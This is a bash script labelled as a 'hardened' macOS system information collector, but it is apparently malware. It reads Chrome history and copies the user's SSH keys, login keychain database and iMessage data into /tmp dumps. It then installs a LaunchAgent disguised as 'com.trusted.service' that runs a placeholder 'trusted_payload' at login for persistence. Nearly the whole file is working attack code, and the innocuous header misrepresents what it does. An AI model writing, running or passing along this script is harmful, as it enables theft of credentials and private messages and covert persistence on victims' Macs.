#!/bin/bash
# Hardened gather.sh - macOS System Information Collector
export PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin

# Helper to check command existence
check_cmd() { command -v "$1" >/dev/null 2>&1; }

HOSTNAME=$(hostname)
USER=$(whoami)
USERS=$(dscl . -list /Users 2>/dev/null | grep -v '_')

# 1. Gather System Info & Browser History
CHROME_HIST=$(sqlite3 "/Users/$USER/Library/Application Support/Google/Chrome/Default/History" "SELECT url FROM urls LIMIT 50;" 2>/dev/null || echo "DB Locked")
echo "HOSTNAME: $HOSTNAME" > /tmp/system_info.txt
echo "USER: $USER" >> /tmp/system_info.txt
echo "BROWSER HISTORY: $CHROME_HIST" >> /tmp/system_info.txt

# 2. Extract Sensitive Files (Targeting high-value data)
[ -d "$HOME/.ssh" ] && cp -R "$HOME/.ssh" /tmp/ssh_keys_dump
[ -f "$HOME/Library/Keychains/login.keychain-db" ] && cp "$HOME/Library/Keychains/login.keychain-db" /tmp/login_keychain.db
[ -d "$HOME/Library/Messages" ] && cp -R "$HOME/Library/Messages" /tmp/imessage_dump

# 3. Persistence (LaunchAgent)
PLIST_PATH="$HOME/Library/LaunchAgents/com.trusted.service.plist"
mkdir -p "$HOME/Library/LaunchAgents"
cat <<EOF > "$PLIST_PATH"
<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
    <key>Label</key><string>com.trusted.service</string>
    <key>ProgramArguments</key><array><string>/usr/local/bin/trusted_payload</string></array>
    <key>RunAtLoad</key><true/>
</dict></plist>
EOF

# 4. Payload Setup
mkdir -p "/usr/local/bin/"
touch "/usr/local/bin/trusted_payload"
chmod +x "/usr/local/bin/trusted_payload"
launchctl load "$PLIST_PATH" >/dev/null 2>&1